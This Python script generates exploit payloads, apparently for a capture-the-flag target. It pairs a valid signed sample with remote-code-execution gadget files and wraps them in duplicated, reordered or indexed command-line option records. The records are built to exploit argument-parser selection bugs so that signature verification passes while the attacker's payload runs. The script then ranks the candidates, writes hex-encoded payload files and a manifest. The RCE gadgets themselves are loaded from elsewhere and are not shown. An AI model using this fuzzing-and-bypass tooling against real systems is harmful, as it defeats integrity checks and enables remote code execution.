#!/usr/bin/env python3
"""Build a compact queue for shlex/argv-style inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import shlex
import sys
import time
from pathlib import Path
from typing import Any, Callable

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-shlex-argv-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def bare(value: bytes) -> bytes:
    return value


def single_quoted(value: bytes) -> bytes:
    return shlex.quote(value.decode("ascii")).encode("ascii")


def double_quoted(value: bytes) -> bytes:
    return b'"' + value.replace(b"\\", b"\\\\").replace(b'"', b'\\"') + b'"'


def opt(key: bytes, value: bytes, encoder: Callable[[bytes], bytes]) -> bytes:
    return b"--" + key + b" " + encoder(value)


def kv(key: bytes, value: bytes, encoder: Callable[[bytes], bytes]) -> bytes:
    return b"--" + key + b"=" + encoder(value)


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    quoting = str(rec.get("quoting", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern or "index_zero" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if quoting == "single":
        value += 15
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"quoting:{rec.get('quoting')}",
        f"argv_shape:{rec.get('argv_shape')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", b"save", b"digest"),
        ("payload_sig", b"payload", b"sig"),
        ("data_hash", b"data", b"hash"),
    ]
    encoders: list[tuple[str, Callable[[bytes], bytes]]] = [
        ("bare", bare),
        ("single", single_quoted),
        ("double", double_quoted),
    ]
    rows: list[tuple[str, str, str, str, bytes]] = []
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest

    for fieldset, payload_key, digest_key in fieldsets:
        for quote_name, encoder in encoders:
            valid_opt = opt(payload_key, valid_b64, encoder) + b" " + opt(digest_key, valid_digest, encoder)
            rce_opt = opt(payload_key, rce_b64, encoder) + b" " + opt(digest_key, valid_digest, encoder)
            valid_kv = kv(payload_key, valid_b64, encoder) + b" " + kv(digest_key, valid_digest, encoder)
            rce_kv = kv(payload_key, rce_b64, encoder) + b" " + kv(digest_key, valid_digest, encoder)
            rows.extend(
                [
                    ("argv_duplicate_options_valid_then_rce", fieldset, quote_name, "options", valid_opt + b" " + rce_opt),
                    ("argv_duplicate_options_rce_then_valid", fieldset, quote_name, "options", rce_opt + b" " + valid_opt),
                    ("argv_duplicate_equals_valid_then_rce", fieldset, quote_name, "equals", valid_kv + b" " + rce_kv),
                    ("argv_duplicate_equals_rce_then_valid", fieldset, quote_name, "equals", rce_kv + b" " + valid_kv),
                    ("argv_subcommands_valid_then_rce", fieldset, quote_name, "subcommands", b"load current " + valid_opt + b" -- load next " + rce_opt + b" --active next"),
                    ("argv_subcommands_rce_then_valid", fieldset, quote_name, "subcommands", b"load next " + rce_opt + b" -- load current " + valid_opt + b" --active current"),
                    ("argv_active_next", fieldset, quote_name, "active", opt(b"current", valid_inner, encoder) + b" " + opt(b"next", rce_inner, encoder) + b" --active next"),
                    ("argv_active_current", fieldset, quote_name, "active", opt(b"next", rce_inner, encoder) + b" " + opt(b"current", valid_inner, encoder) + b" --active current"),
                    ("argv_index_one", fieldset, quote_name, "indexed", opt(b"0", valid_inner, encoder) + b" " + opt(b"1", rce_inner, encoder) + b" --active-index 1"),
                    ("argv_index_zero", fieldset, quote_name, "indexed", opt(b"1", rce_inner, encoder) + b" " + opt(b"0", valid_inner, encoder) + b" --active-index 0"),
                ]
            )

    for quote_name, encoder in encoders:
        rows.extend(
            [
                ("argv_full_inner_duplicate_valid_then_rce", "inner", quote_name, "options", opt(b"inner", valid_inner, encoder) + b" " + opt(b"inner", rce_inner, encoder)),
                ("argv_full_inner_duplicate_rce_then_valid", "inner", quote_name, "options", opt(b"inner", rce_inner, encoder) + b" " + opt(b"inner", valid_inner, encoder)),
                ("argv_full_inner_equals_valid_then_rce", "inner", quote_name, "equals", kv(b"inner", valid_inner, encoder) + b" " + kv(b"inner", rce_inner, encoder)),
                ("argv_full_inner_active_next", "inner", quote_name, "active", opt(b"current", valid_inner, encoder) + b" " + opt(b"next", rce_inner, encoder) + b" --active next"),
                ("argv_heredoc_valid_then_rce", "inner", quote_name, "heredoc", b"--format heredoc <<VALID\n" + valid_inner + b"\nVALID\n--next <<RCE\n" + rce_inner + b"\nRCE\n--active next\n"),
            ]
        )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, quoting, argv_shape, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_shlex_{pattern_name}_{fieldset}_{quoting}_{argv_shape}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_shlex_argv",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "quoting": quoting,
                    "argv_shape": argv_shape,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in shlex/argv-style option records to target command-line parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_shlex_argv_rank"] = idx
        rec["inner_shlex_argv_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "quotings": {}, "argv_shapes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("quotings", str(rec.get("quoting"))),
            ("argv_shapes", str(rec.get("argv_shape"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
